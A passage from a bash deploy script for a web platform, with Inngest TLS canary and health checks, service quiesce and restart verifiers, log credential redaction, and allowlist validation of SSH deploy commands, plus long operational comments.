# Bearer, the same derivation lib/inngest/list-runs.ts uses); (3) one real in-container send of the synthetic event
# `soleur.tls-canary.ping` (no function triggers on it: apps/web-platform/test/server/inngest/tls-canary-event-no-trigger.test.ts)
# through the event API the SDK posts to; (4) a NEGATIVE CONTROL in the same container with the CA withheld
# (`env -u NODE_EXTRA_CA_CERTS`), which must fail with a certificate-verification error - a container that trusts everything would
# otherwise pass every other check; (5) the registry read over https is non-empty. The scripts print fixed tokens only (never an
# env value, a key or a response body) and the host parses them anchored, so anything else is a failure. Each positive check prints
# `ok` or `fail[:<CAUSE>]` where CAUSE is mapped inside the container from a FIXED allowlist (errno / TLS-verification codes, `HTTP_<status>`,
# `EMPTY`, else `other`; never raw error text), so the `canary_failed` event reads `check=<name> cause=<token>` and a failed check is not a
# boolean (egress dropped = ETIMEDOUT/ECONNREFUSED, Node not trusting the pin = DEPTH_ZERO_SELF_SIGNED_CERT, the listener answering = HTTP_5xx).
# The inspect check names its FIRST failing condition, in a fixed order: `cause=inspect_failed` (docker inspect failed or printed nothing),
# `url_count` (INNGEST_BASE_URL= is not on exactly one line), `url_value` (that one line is not the https URL), `ca_count`
# (NODE_EXTRA_CA_CERTS= is not on exactly one line), `ca_value` (that one line is not the pinned path), followed by four fixed integers
# clamped to 99: `url_lines` `url_https` `ca_lines` `ca_ok`. Never a value, a key or raw text: the event is integers and fixed tokens only.
# Docker keeps BOTH entries when a key is in the env-file and on a -e flag, which is why the deploy scrubs the two names from the
# env-file (inngest_link_scrub_env_file) and this check stays strict: a real duplicate still fails.
# Sets CANARY_FAIL_REASON: canary_inngest_link_inspect_failed for the inspect check (usually the container was handed the wrong env, a
# composition defect; cause=inspect_failed is the daemon call itself failing), canary_inngest_link_failed for every in-container check
# (egress, TLS, registry). A literal per branch, never built from the cause. The cause lives in the event (Better Stack tag ci-deploy,
# Sentry op=inngest-link).
INNGEST_LINK_CANARY_POS='const c=require("crypto"),b=process.env.INNGEST_BASE_URL,o=[];const g=v=>typeof v==="string"?v:"";const w=e=>{const x=g(e&&e.cause&&e.cause.code)||g(e&&e.code)||g(e&&e.name);return /^(ECONNREFUSED|ECONNRESET|ETIMEDOUT|EHOSTUNREACH|ENETUNREACH|EAI_AGAIN|UND_ERR_[A-Z_]{1,30}|DEPTH_ZERO_SELF_SIGNED_CERT|SELF_SIGNED_CERT_IN_CHAIN|UNABLE_TO_VERIFY_LEAF_SIGNATURE|UNABLE_TO_GET_ISSUER_CERT_LOCALLY|CERT_HAS_EXPIRED|ERR_TLS_[A-Z_]{1,30}|TimeoutError|AbortError|SyntaxError)$/.test(x)?x:"other"};const k=(n,v)=>o.push(n+"="+(v?"fail:"+v:"ok"));const h=r=>r.status===200?"":"HTTP_"+r.status;const hs=s=>{const p=(s.match(/^signkey-\w+-/)||[""])[0];return p+c.createHash("sha256").update(s.slice(p.length),"hex").digest("hex")};const t=(u,x)=>fetch(u,Object.assign({signal:AbortSignal.timeout(15000)},x));(async()=>{try{k("health",h(await t(b+"/health")))}catch(e){k("health",w(e))}try{k("events",h(await t(b+"/v1/events?limit=1",{headers:{Authorization:"Bearer "+hs(process.env.INNGEST_SIGNING_KEY||"")}})))}catch(e){k("events",w(e))}try{k("send",h(await t(b+"/e/"+encodeURIComponent(process.env.INNGEST_EVENT_KEY||""),{method:"POST",headers:{"content-type":"application/json"},body:JSON.stringify([{name:"soleur.tls-canary.ping",data:{canary:true}}])})))}catch(e){k("send",w(e))}try{const r=await t(b+"/v0/gql",{method:"POST",headers:{"content-type":"application/json"},body:JSON.stringify({query:"query{functions{id}}"})});const j=await r.json();k("registry",r.status!==200?"HTTP_"+r.status:(Array.isArray(j&&j.data&&j.data.functions)&&j.data.functions.length>0?"":"EMPTY"))}catch(e){k("registry",w(e))}console.log("inngest_link_canary "+o.join(" "))})()'
INNGEST_LINK_CANARY_NEG='fetch(process.env.INNGEST_BASE_URL+"/health",{signal:AbortSignal.timeout(15000)}).then(()=>console.log("inngest_link_canary_neg=accepted"),e=>{const c=(e&&e.cause&&e.cause.code)||"";console.log("inngest_link_canary_neg="+(/^(DEPTH_ZERO_SELF_SIGNED_CERT|SELF_SIGNED_CERT_IN_CHAIN|UNABLE_TO_VERIFY_LEAF_SIGNATURE|UNABLE_TO_GET_ISSUER_CERT_LOCALLY|ERR_TLS_CERT_ALTNAME_INVALID)$/.test(c)?"verify_error":"other"))})'
inngest_link_canary_check() {
  local cname="soleur-web-platform-canary" envs="" out="" rc=0 irc=0 why="" cause="none" part name val
  local url_n=0 https_n=0 ca_n=0 ca_ok=0
  local -a parts
  [[ "$INNGEST_LINK_CA_STRICT" == 1 ]] || return 0
  envs="$(docker inspect --format '{{range .Config.Env}}{{println .}}{{end}}' "$cname" 2>/dev/null)" || irc=$?
  # the four counts the event reports (grep -c prints 0 and exits 1 on no match; each is a fixed integer, clamped to 99)
  url_n="$(printf '%s\n' "$envs" | grep -c '^INNGEST_BASE_URL=')" || true
  https_n="$(printf '%s\n' "$envs" | grep -cxF "INNGEST_BASE_URL=$INNGEST_LINK_HTTPS_URL")" || true
  ca_n="$(printf '%s\n' "$envs" | grep -c '^NODE_EXTRA_CA_CERTS=')" || true
  ca_ok="$(printf '%s\n' "$envs" | grep -cxF 'NODE_EXTRA_CA_CERTS=/etc/soleur/inngest-ca.pem')" || true
  url_n="$(_inngest_link_count99 "$url_n")"; https_n="$(_inngest_link_count99 "$https_n")"
  ca_n="$(_inngest_link_count99 "$ca_n")"; ca_ok="$(_inngest_link_count99 "$ca_ok")"
  if [[ "$irc" -ne 0 || -z "$envs" ]]; then why="inspect"; cause="inspect_failed"
  elif [[ "$url_n" != 1 ]]; then why="inspect"; cause="url_count"
  elif [[ "$https_n" != 1 ]]; then why="inspect"; cause="url_value"
  elif [[ "$ca_n" != 1 ]]; then why="inspect"; cause="ca_count"
  elif [[ "$ca_ok" != 1 ]]; then why="inspect"; cause="ca_value"
  fi
  if [[ -z "$why" ]]; then
    out="$(timeout 90 docker exec "$cname" /usr/local/bin/node -e "$INNGEST_LINK_CANARY_POS" 2>/dev/null)" || rc=$?
    # each check is `ok` or `fail[:<CAUSE>]` (a bounded [A-Za-z0-9_] token the in-container script maps from a fixed allowlist, else `other`)
    if [[ "$rc" -ne 0 || ! "$out" =~ ^inngest_link_canary\ health=(ok|fail(:[A-Za-z0-9_]{1,40})?)\ events=(ok|fail(:[A-Za-z0-9_]{1,40})?)\ send=(ok|fail(:[A-Za-z0-9_]{1,40})?)\ registry=(ok|fail(:[A-Za-z0-9_]{1,40})?)$ ]]; then
      why="no_verdict"
    else
      read -r -a parts <<< "${out#inngest_link_canary }"
      for part in "${parts[@]}"; do
        name="${part%%=*}"; val="${part#*=}"
        if [[ "$val" != ok ]]; then
          why="$name"; cause="${val#fail}"; cause="${cause#:}"; cause="${cause:-unknown}"
          break
        fi
      done
    fi
  fi
  if [[ -z "$why" ]]; then
    rc=0
    out="$(timeout 90 docker exec "$cname" env -u NODE_EXTRA_CA_CERTS /usr/local/bin/node -e "$INNGEST_LINK_CANARY_NEG" 2>/dev/null)" || rc=$?
    if [[ "$rc" -ne 0 || "$out" != "inngest_link_canary_neg=verify_error" ]]; then
      why="negative_control"
      cause="${out#inngest_link_canary_neg=}"; [[ "$rc" -eq 0 && "$cause" =~ ^[a-z_]{1,20}$ ]] || cause="no_verdict"
    fi
  fi
  if [[ -n "$why" ]]; then
    if [[ "$why" == inspect ]]; then
      inngest_link_event canary_failed error "check=$why cause=$cause url_lines=$url_n url_https=$https_n ca_lines=$ca_n ca_ok=$ca_ok"
      CANARY_FAIL_REASON="canary_inngest_link_inspect_failed"
    else
      inngest_link_event canary_failed error "check=$why cause=$cause"
      CANARY_FAIL_REASON="canary_inngest_link_failed"
    fi
    return 1
  fi
  inngest_link_event canary_ok info "checks=inspect,health,events,send,registry,negative_control"
  return 0
}
# <<< inngest-link-resolver <<<

# Verify inngest-server is healthy after restart (#4538), with an ADVISORY
# cron-plan check (#4650 / AC9, reframed #5159).
# /health is the HARD liveness gate: returns 1 if the server never became
# reachable (a dead process must fail the deploy).
# The cron-plan check is ADVISORY: a standalone inngest-server restart DE-PLANS
# all cron triggers, and they re-arm ONLY asynchronously — via a web-platform
# redeploy (the fresh app boot re-registers, #5196 → immediate re-arm) or
# the server's one-minute cron health check, for a function still in its store. A
# function missing from the store returns only by an app registration (#12787). A loopback
# `PUT /api/inngest` does NOT re-arm them (it's a `modified:false` no-op,
# proven #5159). So after /health passes we poll /v1/functions a FEW times
# best-effort: if a cron trigger appears we log success; if not, we log an
# advisory and STILL return 0. Persistent de-plans are caught out-of-band by
# the Sentry cron monitors (the H9b safety net), NOT by failing the deploy.
# Uses `|| true` after curl instead of set +e/-e toggle — toggling set -e
# inside a function re-enables it globally and causes the caller's non-zero
# capture (`VERIFY_RC=$?`) to never execute.
verify_inngest_health() {
  local max_attempts="${1:-10}"
  local interval="${2:-3}"
  # Advisory cron-plan probe budget (#5159). Best-effort only: crons re-arm
  # async (redeploy or the cron health check), so a few attempts suffice to catch the
  # common fast-resync case. A missing cron after these attempts is NOT a deploy
  # failure — the Sentry cron monitors are the real safety net. Plain constant,
  # NOT a positional default — the call sites must stay arg-less
  # (ci-deploy.test.sh wiring grep), so a third parameter would be a knob nobody
  # is allowed to turn.
  local cron_max_attempts=10
  local response=""
  local healthy=0

  for i in $(seq 1 "$max_attempts"); do
    response=$(curl -sf --max-time 5 http://127.0.0.1:8288/health 2>/dev/null) || true

    if [[ -n "$response" ]]; then
      logger -t "$LOG_TAG" "INNGEST_HEALTH: healthy=true (attempt $i/$max_attempts)"
      healthy=1
      break
    fi
    logger -t "$LOG_TAG" "INNGEST_HEALTH: attempt $i/$max_attempts — connection failed or empty response"
    sleep "$interval"
  done

  if [[ "$healthy" -ne 1 ]]; then
    logger -t "$LOG_TAG" "INNGEST_HEALTH: healthy=false after $max_attempts attempts"
    return 1
  fi

  # Durable-backend HARD gate (#5450). Phase-0 verdict 0.3: inngest FAILS CLOSED
  # on an *unreachable* backend (so /health=200 above already proves a configured
  # backend is reachable — inngest won't serve otherwise). The residual silent
  # risk is *flags-absent*: a templating/image regression that drops the backend
  # flags → inngest defaults to in-memory Redis (non-durable) WHILE /health=200.
  # This gate is a CONSISTENCY assertion: when the durable backend is configured the
  # queue MUST also have inngest-redis active, or the deploy fails loud. It is
  # transparent to pre-migration / rollback states (sentinel absent → skip), so a
  # `--sqlite-dir`-only rollback still passes. Reads only the CONFIGURED ExecStart
  # ($VAR form — no secret value) + unit activeness; never logs the connection string.
  # Detection sentinel (#5560): the durable backend is detected by the NON-SECRET
  # --postgres-max-open-conns flag, NOT --postgres-uri/--redis-uri — those are now
  # delivered via the doppler-run ENVIRONMENT (never argv) so they no longer appear
  # in the ExecStart. inngest-bootstrap.sh writes --postgres-max-open-conns ONLY in
  # the durable branch (present iff durable). Build-time flag presence is separately
  # drift-guarded in inngest.test.sh; parser token-parity in inngest-inventory.test.sh.
  local exec_start=""
  exec_start=$(systemctl show -p ExecStart inngest-server.service 2>/dev/null || true)
  if [[ "$exec_start" == *'--postgres-max-open-conns'* ]]; then
    if ! systemctl is-active --quiet inngest-redis.service; then
      logger -t "$LOG_TAG" "INNGEST_DURABLE: FAIL — durable backend configured but inngest-redis.service is not active; armed reminders would not persist"
      return 1
    fi
    logger -t "$LOG_TAG" "INNGEST_DURABLE: ok — durable backend (--postgres-max-open-conns sentinel) configured and inngest-redis.service active"
  else
    # #5547 Gap 2/3: SQLite-only fail-safe ExecStart (Redis was not ready this
    # deploy → inngest-bootstrap wrote the empty BACKEND_FLAGS form). This is NOT
    # a failure — the server is available on the non-durable backend, so do NOT
    # return 1 (that would block a legitimate SQLite-only rollback). This
    # `logger -t "$LOG_TAG"` advisory is the AUTHORITATIVE no-SSH carrier for the
    # degraded state: LOG_TAG=ci-deploy is in Vector Source 4's tag allowlist →
    # Better Stack Logs. (The bootstrap-stderr INNGEST_DURABLE_DEGRADED marker is
    # NOT a carrier on this 0-exit path — ci-deploy reads $BOOTSTRAP_STDERR only
    # on a non-zero bootstrap exit.)
    logger -t "$LOG_TAG" "INNGEST_DURABLE: advisory — inngest-server running SQLite-only (non-durable); durable Redis was not ready this deploy (#5547). Server is available; armed reminders will NOT survive a host rebuild until a deploy with Redis ready."
  fi

  # Cron-plan probe (#4650 / AC9, ADVISORY post-#5159, #5520): /health proves
  # only process liveness. A standalone inngest restart de-plans cron triggers;
  # they re-arm async (web-platform redeploy → re-registration, or the
  # server's cron health check). Best-effort poll /v0/gql for a
  # re-armed cron trigger; if none appears, log an advisory and STILL succeed
  # (the Sentry cron monitors are the real safety net). GET /v1/functions is an
  # unregistered 404 in inngest v1.53.0 (#5520); the GraphQL `functions` field
  # on /v0/gql returns triggers as {type,value} objects — cron triggers carry
  # type="CRON". Dependency-free substring match on `"type":"CRON"` in the
  # minified GQL response (jq is not a host dependency).
  local functions_body=""
  for i in $(seq 1 "$cron_max_attempts"); do
    functions_body=$(curl -sf --max-time 5 -X POST -H "Content-Type: application/json" -d '{"query":"{ functions { triggers { type value } } }"}' http://127.0.0.1:8288/v0/gql 2>/dev/null) || true

    if [[ "$functions_body" == *'"type":"CRON"'* ]]; then
      logger -t "$LOG_TAG" "INNGEST_CRON_PLAN: ok — registry has >=1 cron-triggered function (attempt $i/$cron_max_attempts)"
      return 0
    fi
    logger -t "$LOG_TAG" "INNGEST_CRON_PLAN: attempt $i/$cron_max_attempts — no cron trigger present in registry yet"
    sleep "$interval"
  done

  logger -t "$LOG_TAG" "INNGEST_CRON_PLAN: advisory — no cron trigger re-armed yet; a standalone inngest restart de-plans crons until a web-platform redeploy (re-registration) or the server's cron health check re-arms them (#5159, #12787). NOT failing the deploy — Sentry cron monitors are the H9b safety net."
  return 0
}

# Single-source "is the inngest unit enabled at boot?" (enabled|enabled-runtime).
# Both verify_inngest_quiesced (fail-branch) and the enable handler (ok-branch) use this
# so the set of enabled-like states stays defined in ONE place. Exotic states
# (indirect/alias/generated/static/disabled) are intentionally NOT "enabled" here.
inngest_unit_enabled() {
  case "$(systemctl is-enabled inngest-server.service 2>/dev/null || true)" in
    enabled|enabled-runtime) return 0 ;;
    *) return 1 ;;
  esac
}

# Quiesce state of the web inngest unit (ADR-100 amendment 2026-09-14, CTO ruling): the
# systemd shape says "must not be started"; the marker says "a deliberate op=quiesce-web".
# Prints exactly one of: quiesced | disabled_unattributed | not_quiesced. Byte-identical in
# ci-deploy.sh, inngest-inventory.sh and inngest-rearm-reminders.sh (parity test pins it).
inngest_quiesce_state() {
  local a e m me ae ae_epoch
  a="$(systemctl is-active inngest-server.service 2>/dev/null || true)"
  e="$(systemctl is-enabled inngest-server.service 2>/dev/null || true)"
  if [[ ! ( ( "$a" == inactive || "$a" == failed ) && "$e" == disabled ) ]]; then
    echo not_quiesced
    return 0
  fi
  m="${INNGEST_QUIESCE_MARKER:-/var/lib/inngest/quiesced-by-op}"
  me="$(jq -r 'if (.v == 1 and (.epoch | type) == "number") then (.epoch | floor | tostring) else "" end' "$m" 2>/dev/null || true)"
  if [[ ! "$me" =~ ^[0-9]{9,11}$ ]]; then
    echo disabled_unattributed
    return 0
  fi
  ae="$(systemctl show -p ActiveEnterTimestamp --value inngest-server.service 2>/dev/null || true)"
  if [[ -n "$ae" && "$ae" != "n/a" ]]; then
    ae_epoch="$(date -d "$ae" +%s 2>/dev/null || true)"
    if [[ "$ae_epoch" =~ ^[0-9]+$ ]] && (( ae_epoch > me )); then
      echo disabled_unattributed
      return 0
    fi
  fi
  echo quiesced
}

# _quiesce_err_scrub: redact connection strings + credentials from UNTRUSTED capture stderr before
# it reaches journald (tag ci-deploy → Vector → Better Stack). Mirrors _pf_scrub in
# inngest-inventory.sh: URIs, user:pass@host, password= (quoted and bare), and multi-key libpq DSN
# key=value runs. Control chars become spaces first so tokens are not welded together. Runs AFTER
# _cred_err_tail (contract §6) and also BEFORE it: the tail keeps only the last 200 chars, and a
# cut through a URI would otherwise strip the scheme and leave a password fragment no rule matches.
# Reads stdin, writes stdout.
_quiesce_err_scrub() {
  LC_ALL=C tr '\000-\037\177' '[ *]' \
    | sed -E -e 's#[a-zA-Z][a-zA-Z0-9+.-]*://[^[:space:]"]*#<uri-redacted>#g' \
             -e 's#[A-Za-z0-9._%+-]+:[^[:space:]"@/]*@[A-Za-z0-9.-]+#<cred-redacted>#g' \
             -e 's#(password|pgpassword)[[:space:]]*=[[:space:]]*\\*"[^"\\]*\\*"#\1=<redacted>#gI' \
             -e "s#(password|pgpassword)[[:space:]]*=[[:space:]]*'[^']*'#\\1=<redacted>#gI" \
             -e 's#(password|pgpassword)[[:space:]]*=[^[:space:]",;\\]*#\1=<redacted>#gI' \
             -e 's#(^|[[:space:]])(host|hostaddr|port|dbname|user|password|sslmode|sslrootcert|connect_timeout|application_name|target_session_attrs)=[^[:space:]"]*(([[:space:]]|\\[nrt])+(host|hostaddr|port|dbname|user|password|sslmode|sslrootcert|connect_timeout|application_name|target_session_attrs)=[^[:space:]"]*)+#\1<dsn-redacted>#g'
}

# Verify inngest-server is QUIESCED (#6178, op=quiesce-web). The goal state is
# NOT-serving AND NOT-enabled — verifying only not-serving is a proxy that defeats the
# disable's purpose (data-integrity P1-A): a disable-failure on a unit WITH an [Install]
# section would pass as quiesced while still enabled → a mid-window reboot re-arms the old
# scheduler → the exact double-fire the disable prevents.
#
# Return codes (the handler maps them to reasons):
#   0 = quiesced (not-serving AND unit-inactive AND not-enabled)
#   1 = still serving/active  → inngest_still_serving
#   2 = still enabled         → inngest_still_enabled
#
# The /health poll is the MIRROR-IMAGE polarity of verify_inngest_health: that helper
# breaks on the FIRST success; this one must declare not-serving ONLY when EVERY probe
# fails. Return-on-first-failure is WRONG — a briefly-busy live scheduler (e.g. a GC
# pause) would false-read as quiesced. Probe budget is env-overridable (tests) and
# drift-guarded against the workflow poll window (ci-deploy.test.sh #6178).
verify_inngest_quiesced() {
  local max_attempts="${QUIESCE_PROBE_ATTEMPTS:-10}"
  local interval="${QUIESCE_PROBE_INTERVAL:-3}"
  local i served=0

  for i in $(seq 1 "$max_attempts"); do
    if curl -sf --max-time 5 http://127.0.0.1:8288/health >/dev/null 2>&1; then
      logger -t "$LOG_TAG" "INNGEST_QUIESCE: /health SERVED on attempt $i/$max_attempts — STILL RUNNING"
      served=1
      break
    fi
    logger -t "$LOG_TAG" "INNGEST_QUIESCE: /health down (attempt $i/$max_attempts)"
    sleep "$interval"
  done

  if [[ "$served" -eq 1 ]]; then
    return 1
  fi

  # /health is down across EVERY probe. ALSO require the unit to be inactive — the
  # double-fire risk is the scheduler EXECUTING queued jobs, which can outlive /health
  # in a shutdown/crash-loop window (arch P2-3). is-active is read-only (no sudo).
  if systemctl is-active --quiet inngest-server.service; then
    logger -t "$LOG_TAG" "INNGEST_QUIESCE: /health down but unit is STILL ACTIVE — not quiesced"
    return 1
  fi

  # Not-serving confirmed. Now assert NOT-enabled (the load-bearing half). is-enabled is
  # read-only (no sudo). `static` / no-[Install] / `masked` are benign (the unit cannot
  # auto-start on boot) → OK; only `enabled`/`enabled-runtime` (a live [Install] symlink)
  # is a FAIL — a mid-window reboot would re-arm the old scheduler.
  local enabled_state
  enabled_state=$(systemctl is-enabled inngest-server.service 2>/dev/null || true)
  logger -t "$LOG_TAG" "INNGEST_QUIESCE: is-enabled=${enabled_state:-<empty>}"
  if inngest_unit_enabled; then
    logger -t "$LOG_TAG" "INNGEST_QUIESCE: unit STILL ENABLED (state=$enabled_state) — a reboot would re-arm it"
    return 2
  fi
  return 0
}

# Verify vector.service was actually restarted (#11920). `try-restart` on an INACTIVE unit is a
# SILENT exit-0 no-op, so the sudo return code alone can never prove the restart — this check is
# the gate. Pass = `is-active` reports active AND the unit's ActiveEnterTimestamp advanced PAST
# the baseline the handler captured BEFORE the verb (a still-active unit whose timestamp did not
# move was not restarted). Both queries are read-only (no sudo), matching inngest_quiesce_state's
# reads. Deliberately NOT a /health probe: vector's serving surface is telemetry shipping, and
# `doppler run` env resolution sits between unit-start and pipeline-readiness, so the unit-state +
# fresh-timestamp pair is the checkable contract.
#   arg 1: baseline epoch seconds (0 when the unit carried no prior timestamp). REQUIRED —
#     a `${1:-N}` default here would be a second match for the #5145 drift guard's
#     exactly-one-extraction pin on that shape (ci-deploy.test.sh).
#   rc 0: restarted + active · rc 1: unverified → vector_restart_unverified
verify_vector_restart() {
  local baseline_epoch="$1"
  [[ "$baseline_epoch" =~ ^[0-9]+$ ]] || baseline_epoch=0
  local a ae ae_epoch
  a="$(systemctl is-active vector.service 2>/dev/null || true)"
  if [[ "$a" != "active" ]]; then
    logger -t "$LOG_TAG" "VECTOR_RESTART_VERIFY: is-active=${a:-<empty>} — try-restart left the unit not-active (an inactive vector stays inactive by design)"
    return 1
  fi
  ae="$(systemctl show -p ActiveEnterTimestamp --value vector.service 2>/dev/null || true)"
  ae_epoch="$(date -d "$ae" +%s 2>/dev/null || true)"
  if [[ ! "$ae_epoch" =~ ^[0-9]+$ || "$ae_epoch" -le "$baseline_epoch" ]]; then
    logger -t "$LOG_TAG" "VECTOR_RESTART_VERIFY: ActiveEnterTimestamp did not advance (baseline=${baseline_epoch} now=${ae_epoch:-unparseable})"
    return 1
  fi
  logger -t "$LOG_TAG" "VECTOR_RESTART_VERIFY: ok — active, ActiveEnterTimestamp ${baseline_epoch} → ${ae_epoch}"
  return 0
}

# Exact allowlist of valid images per component (not prefix match -- prevents suffix injection).
declare -A ALLOWED_IMAGES=(
  [web-platform]="ghcr.io/jikig-ai/soleur-web-platform"
  [inngest]="ghcr.io/jikig-ai/soleur-inngest-bootstrap"
)
readonly -a ALLOWED_IMAGE_ORGS=("jikig-ai" "soleur-ai")

# Log truncated command to avoid persisting attacker payloads to syslog
logger -t "$LOG_TAG" "SSH_ORIGINAL_COMMAND: ${SSH_ORIGINAL_COMMAND:0:200}"

if [[ -z "${SSH_ORIGINAL_COMMAND:-}" ]]; then
  logger -t "$LOG_TAG" "REJECTED: no command provided"
  echo "Error: no command provided" >&2
  final_write_state 1 "command_missing"
  exit 1
fi

# Validate field count (exactly 4 fields expected: deploy <component> <image> <tag>)
field_count=$(printf '%s\n' "$SSH_ORIGINAL_COMMAND" | wc -w)
if [[ "$field_count" -ne 4 ]]; then
  logger -t "$LOG_TAG" "REJECTED: expected 4 fields, got $field_count"
  echo "Error: malformed command (expected 4 fields, got $field_count)" >&2
  final_write_state 1 "command_malformed"
  exit 1
fi

# Parse command -- read -r prevents backslash interpretation in untrusted input
read -r ACTION COMPONENT IMAGE TAG <<< "$SSH_ORIGINAL_COMMAND"

# Validate action
if [[ "$ACTION" != "deploy" ]] && [[ "$ACTION" != "restart" ]] \
   && [[ "$ACTION" != "quiesce" ]] && [[ "$ACTION" != "enable" ]] && [[ "$ACTION" != "flush-count" ]]; then
  logger -t "$LOG_TAG" "REJECTED: unknown action '$ACTION'"
  echo "Error: unknown action '$ACTION'" >&2
  final_write_state 1 "action_unknown"
  exit 1
fi

if [[ "$ACTION" == "restart" ]]; then
  # restart inngest _ latest — lightweight systemctl restart (#4538).
  # restart vector _ _ — no-SSH telemetry-pipeline restart, the egress-token-rotation
  # lever (#11920). Only inngest and vector are restartable; web-platform restart is
  # docker-level.
  if [[ "$COMPONENT" != "inngest" && "$COMPONENT" != "vector" ]]; then
    logger -t "$LOG_TAG" "REJECTED: component '$COMPONENT' is not restartable"
    echo "Error: component '$COMPONENT' is not restartable" >&2
    final_write_state 1 "component_not_restartable"
    exit 1
  fi
  logger -t "$LOG_TAG" "ACCEPTED: restart $COMPONENT"
elif [[ "$ACTION" == "quiesce" ]]; then
  # quiesce inngest _ _ — no-SSH web-host scheduler stop+disable (#6178, op=quiesce-web).
  # Only inngest is quiescible (the dedicated-host cutover 2.2 gap).
  if [[ "$COMPONENT" != "inngest" ]]; then
    logger -t "$LOG_TAG" "REJECTED: component '$COMPONENT' is not quiescible"
    echo "Error: component '$COMPONENT' is not quiescible" >&2
    final_write_state 1 "component_not_quiescible"
    exit 1
  fi
  logger -t "$LOG_TAG" "ACCEPTED: quiesce $COMPONENT"
elif [[ "$ACTION" == "enable" ]]; then
  # enable inngest _ _ — no-SSH reverse re-enable+start (#6178, op=rollback only).
  if [[ "$COMPONENT" != "inngest" ]]; then
    logger -t "$LOG_TAG" "REJECTED: component '$COMPONENT' is not enableable"
    echo "Error: component '$COMPONENT' is not enableable" >&2
    final_write_state 1 "component_not_enableable"
    exit 1
  fi
  logger -t "$LOG_TAG" "ACCEPTED: enable $COMPONENT"
elif [[ "$ACTION" == "flush-count" ]]; then
  # flush-count <host-key> _ _ — the read-only count of unsaved workspace copies (#12870, ADR-358). It names its host, because the
  # answer describes one host: a request that reaches another one is refused, and it is never fanned out.
  if [[ ! "$COMPONENT" =~ ^[a-z][a-z0-9-]{0,30}$ || "$IMAGE" != "_" || "$TAG" != "_" ]]; then
    logger -t "$LOG_TAG" "REJECTED: flush-count takes a host key and two placeholders"
    echo "Error: malformed flush-count" >&2
    COMPONENT="" IMAGE="" TAG=""
    final_write_state 1 "command_malformed"
    exit 1
  fi
  if [[ -z "$HOST_KEY" || "$COMPONENT" != "$HOST_KEY" ]]; then
    logger -t "$LOG_TAG" "REJECTED: flush-count for $COMPONENT reached host key '${HOST_KEY:-unresolved}'"
    echo "Error: flush-count names another host" >&2
    final_write_state 1 "flush_count_wrong_host"
    exit 1
  fi
  logger -t "$LOG_TAG" "ACCEPTED: flush-count $COMPONENT"
else
  # deploy action — validate image and tag
  # Validate component exists in allowlist
  if [[ -z "${ALLOWED_IMAGES[$COMPONENT]+x}" ]]; then
    logger -t "$LOG_TAG" "REJECTED: unknown component '$COMPONENT'"
    echo "Error: unknown component '$COMPONENT'" >&2
    final_write_state 1 "component_unknown"
    exit 1
  fi

  # Validate image matches exact expected value for this component across allowed orgs (#13471)
  _img_allowed=0
  _img_suffix="${ALLOWED_IMAGES[$COMPONENT]#ghcr.io/*/}"
  for _org in "${ALLOWED_IMAGE_ORGS[@]}"; do
    if [[ "$IMAGE" == "ghcr.io/${_org}/${_img_suffix}" ]]; then
      _img_allowed=1
      break
    fi
  done
  if [[ "$_img_allowed" != "1" ]]; then
    logger -t "$LOG_TAG" "REJECTED: invalid image '$IMAGE' for component '$COMPONENT'"
    echo "Error: invalid image" >&2
    final_write_state 1 "image_mismatch"
    exit 1
  fi

  # Validate tag format (vX.Y.Z)
  if [[ ! "$TAG" =~ ^v[0-9]+\.[0-9]+\.[0-9]+$ ]]; then
    logger -t "$LOG_TAG" "REJECTED: invalid tag '$TAG'"
    echo "Error: invalid tag format" >&2
    final_write_state 1 "tag_malformed"
    exit 1
  fi

  logger -t "$LOG_TAG" "ACCEPTED: deploy $COMPONENT $IMAGE:$TAG"
fi

# Serialize concurrent deploys (webhook may invoke ci-deploy.sh simultaneously).
# CI_DEPLOY_LOCK is overridable for testing; production uses /var/lock/ci-deploy.lock.
#
# FD-200 advisory flock: the lock is held by this bash process for the
# lifetime of the script. Release is implicit -- the kernel closes FD 200
# on process exit (any exit code, including SIGKILL). No manual `flock -u`
# path exists; loser writes reason="lock_contention" (or "flush_count_running", when the holder is a count) and exits non-zero.
# Long-running foreground docker children (prune/pull) close FD 200 via
# `200>&-` (#5062) so an orphaned child — bash SIGKILLed mid-`docker pull`
# before the TERM trap can `pkill` it — cannot hold the lock past this
# script's death. Without that, the flock outlives ci-deploy.sh and blocks
# all future deploys until a webhook restart.
# A "lock_contention" reason on a webhook retry therefore means the prior
# invocation is still in its critical section, NOT a release-path leak.
# See #3398 for the cascading-rerun pattern this serialization produces
# when the upstream poll ceiling is shorter than the realistic deploy
# window.
# --- #7103 R1: make the invocation say who it is ---------------------------------------
# On the 2026-08-01 recovery these three lines were emitted within 97 seconds, all tagged
# ci-deploy under webhook.service — re-queried from Better Stack rather than recalled:
#   18:45:26  soleur-web-platform  ZOT_GATE: active — docker login 10.0.1.30:5000 ok (zot-primary)
#   18:46:39  soleur-web-2         ZOT_GATE: ZOT_REGISTRY_URL unset — GHCR path (dark, pre-provisioning)
#   18:47:03  soleur-web-2         IMAGE_PULL_FAIL: ref=ghcr.io/…:v0.247.5 result=auth_denied recovery_stage=refetch_unavailable
#
# CORRECTION, AND IT MATTERS FOR WHAT THIS MARKER IS FOR. An earlier draft of this comment read
# "the SAME host emitted, 73 seconds apart ... two invocation paths on ONE host". That is wrong:
# host_name, _MACHINE_ID and _BOOT_ID all differ, and the two are joined by the fan-out line
# `FANOUT: peer 10.0.1.11 accepted deploy (HTTP 202)`. The misattribution was itself produced by
# the R3 defect this PR fixes — betterstack-query.sh has no --host flag and its --grep terms
# OR-combine, so a two-host sequence renders as one host's timeline.
#
# So `host_name` already answered "which host", and this marker is NOT needed for that. What the
# record genuinely could not say is which INVOCATION PATH (hook) and which SCRIPT REVISION
# produced a given line — hence hook= and script_sha=, which no sink field supplies. Overstating
# the gap would have justified a field nobody needs.
#
# It was harmless only by coincidence — prod already held that tag and the fall-through target
# was an already-revoked GHCR read PAT. Note web-2's text does not match either arm in this file
# even at HEAD, so it is running a ci-deploy.sh that predates main and will not emit this marker
# at all; that host's stale-script and unprovisioned-ZOT_REGISTRY_URL state is #7103 B4, filed
# separately and deliberately not widened into this PR. (#9151 later delivered the current
# script to web-2 through terraform_data.deploy_pipeline_fix_web2 — the B4 follow-through.)
#
# Emitted AFTER the credential-read block and BEFORE the flock, so it reports credential state
# at the point of USE rather than at parse time. Four fields, deliberately not six: `peers` is
# derivable from hook= and constant at single-host, and `ppid_unit` is webhook.service for both
# hooks — neither discriminates the hypotheses, and an unused field is a maintenance cost that
# reads like evidence.
#
# CLOSED VOCABULARY ONLY. This line rides journald → Vector Source 4 → Better Stack, so it must
